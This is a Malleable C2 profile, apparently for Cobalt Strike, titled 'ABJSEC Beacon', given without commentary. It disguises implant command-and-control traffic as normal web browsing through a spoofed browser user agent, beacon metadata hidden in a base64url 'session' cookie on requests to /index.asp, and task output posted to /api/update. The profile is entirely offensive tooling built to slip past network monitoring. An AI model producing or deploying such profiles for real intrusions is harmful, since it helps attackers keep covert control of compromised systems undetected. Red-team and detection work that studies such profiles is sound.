# Malleable C2 Profile
set sample_name "ABJSEC Beacon";
set useragent "Mozilla/5.0 (Windows NT 10.0; Win64; x64) ...";
http-get {
    set uri "/index.asp";
    client {
        header "Accept" "text/html";
        metadata {
            base64url;
            prepend "session=";
            header "Cookie";
        }
    }
    server {
        header "Content-Type" "text/html";
        output {
            base64url;
            print;
        }
    }
}
http-post {
    set uri "/api/update";
    client {
        header "Content-Type" "application/x-www-form-urlencoded";
        id {
            base64url;
            parameter "id";
        }
        output {
            base64url;
            print;
        }
    }
    server {
        header "Content-Type" "application/json";
        output {
            base64url;
            print;
        }
    }
}